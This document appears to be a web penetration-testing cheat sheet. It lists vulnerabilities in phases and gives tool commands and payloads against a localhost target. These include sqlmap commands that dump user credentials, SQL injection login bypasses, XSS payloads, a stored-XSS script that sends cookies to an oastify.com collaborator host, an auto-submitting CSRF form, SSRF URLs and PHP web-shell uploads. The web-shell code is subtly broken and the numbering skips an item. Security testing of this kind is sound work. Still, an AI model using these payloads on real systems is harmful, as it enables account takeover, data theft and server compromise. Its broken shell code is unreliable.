### **Phase 1: Reconnaissance & Information Gathering**
| S.no | Vulnerability                                                                         |
| ---- | ------------------------------------------------------------------------------------- |
| 1    | Information Disclosure / Banner Grabbing                                              |
| 2    | Vulnerable & Outdated Components                                                      |
| 3    | Vulnerable JavaScript Libraries                                                       |
| 4    | Enabled Directory Listing (upload file using put method, sensitive data been exposed) |
| 5    | Missing Security Headers                                                              |
- Wappalyzer browser extension
- Retire.js browser extension
- ffuf CLI tool
```
ffuf -u https://localhost:8880/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,403 -t 50
```
- gobuster CLI tool
```
gobuster dir -u https://127.0.0.1:8880/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -k
```
- feroxbuster CLI tool
```
feroxbuster -u https://localhost:8880/ -w /usr/share/seclists/Discovery/Web-Content/common.txt --insecure
```
- shcheck CLI tool
```
shcheck.py https://localhost:8880 -d
```
### **Phase 2: Server & Security Configuration Testing**
| S.no | Vulnerability                                    |
| ---- | ------------------------------------------------ |
| 6    | HTTP Response Status Code Mismatch               |
| 7    | Server Confusion (Wrong HTTP Method)             |
| 8    | Verbose Error Handling / Improper Error Handling |
| 9    | Debug Mode Enabled                               |
| 10   | Improper Exception Handling                      |
### **Phase 3: SSL/TLS & Communication Security**
| S.no | Vulnerability                          |
| ---- | -------------------------------------- |
| 11   | Unencrypted Communication              |
| 12   | Missing HSTS Header / SSL Not Enforced |
| 13   | Vulnerable SSL/TLS Version             |
- sslscan (For SSL version checking)
```
sslscan https://localhost:80
```
### **Phase 4: Authentication & Account Security Testing**
| S.no | Vulnerability                                         |
| ---- | ----------------------------------------------------- |
| 15   | Username Enumeration                                  |
| 16   | Phone Number Enumeration                              |
| 17   | SQL Injection (Login Functionality)                   |
| 18   | CAPTCHA Bypass                                        |
| 19   | Missing Rate Limiting                                 |
| 20   | Weak password (Simple passwords, guessable passwords) |
| 21   | Password Change Without Old Password                  |
| 22   | Post Reset Session Behavior                           |
| 23   | OTP Bypass                                            |
- SQL Injection (Login bypass)
```
' OR 1 = 1 -- [Note: Add the space after the double dash for MySQL DBMS only]
```
### **Phase 5: Session Management Testing**
| S.no | Vulnerability                                                                   |
| ---- | ------------------------------------------------------------------------------- |
| 24   | Missing HTTPOnly, Same Site & Secure Flags (Browser -> applications -> cookies) |
| 25   | Session ID store in local storage (Browser -> applications -> local storage)    |
| 26   | Predictable or Weak Session IDs                                                 |
| 27   | Session Fixation                                                                |
| 28   | Missing Session Expiry                                                          |
| 29   | Session Not Invalidated on Logout                                               |
| 30   | Session Reuse Across Users                                                      |
### **Phase 6: Input Validation & Injection Testing**
| S.no | Vulnerability                 |
| ---- | ----------------------------- |
| 31   | SQL Injection                 |
| 32   | Password Stored As Plane Text |
| 33   | XSS (Cross-Site Scripting)    |
- SQL map
```
sqlmap -r /home/kali/Desktop/response.txt --current-db --batch
sqlmap -r /home/kali/Desktop/response.txt --dbms=sqlite --tables --batch
sqlmap -r /home/kali/Desktop/response.txt --dbms=sqlite -T users --columns --batch
sqlmap -r /home/kali/Desktop/response.txt --dbms=sqlite -T users -C username,password --dump --batch
```
- SQL manual
```
' OR 1 = 1 --
' OR 1 = 2 --
' ORDER BY 5 --
' UNION SELECT NULL,NULL,NULL,NULL,NULL --
' UNION SELECT 'a',NULL,NULL,NULL,NULL --
```
- Reflected XSS (Use stored XSS payload in URL and share with victim)
```
# payload 1
"><script>alert('You are hacked!')</script>

# payload 2 
<svg onload=alert(1)>
```
- Stored XSS (Cookie stealing)
```
"><script>
fetch('http://fk36qcfh4sd081zfl8cgih04kvqmec21.oastify.com', {
method: 'POST',
mode: 'no-cors',
body:document.cookie
});
</script>
```
### **Phase 7: Authorization & Business Logic Testing**
| S.no | Vulnerability                            |
| ---- | ---------------------------------------- |
| 34   | IDOR (Insecure Direct Object Reference)  |
| 35   | CSRF Attack (Cross-Site Request Forgery) |
- CSRF payload
```
<form action="https://localhost:8880/dashboard/update-profile" method="POST">
  <input type="hidden" name="email" value="attacker@gmail.com" />
  <input type="hidden" name="password" value="attacker" />
  <input type="submit" value="Submit request" />
</form>
<script>
  history.pushState('', '', '/');
  document.forms[0].submit();
</script>
```
### **Phase 8: Advanced Vulnerability Testing**
| S.no | Vulnerability                                                                                                       |
| ---- | ------------------------------------------------------------------------------------------------------------------- |
| 36   | SSRF Attack (Server-Side Request Forgery)                                                                           |
| 37   | File Upload Vulnerability                                                                                           |
| 38   | Unrestricted File Upload (If uploaded directory listing is not accessible but malicious file successfully uploaded) |
- SSRF
	For Blind SSRF: Use burp suite collaborator, copy URL from their and paste it into the website input field
```
# Normal SSRF

# payload 1
http://127.0.0.1:80/admin

# payload 2
http://127.1:80/admin
```
- File upload (PHP)
```
filename: image.php
Content-Type: application/x-php

<?php execute($_GET('cmd')); ?>
```

- exiftool CLI tool ( For polyglot file upload)
```
exiftool -Comment="<?php execute($_GET('cmd')); ?>" image.jpg -o polyglot.php
```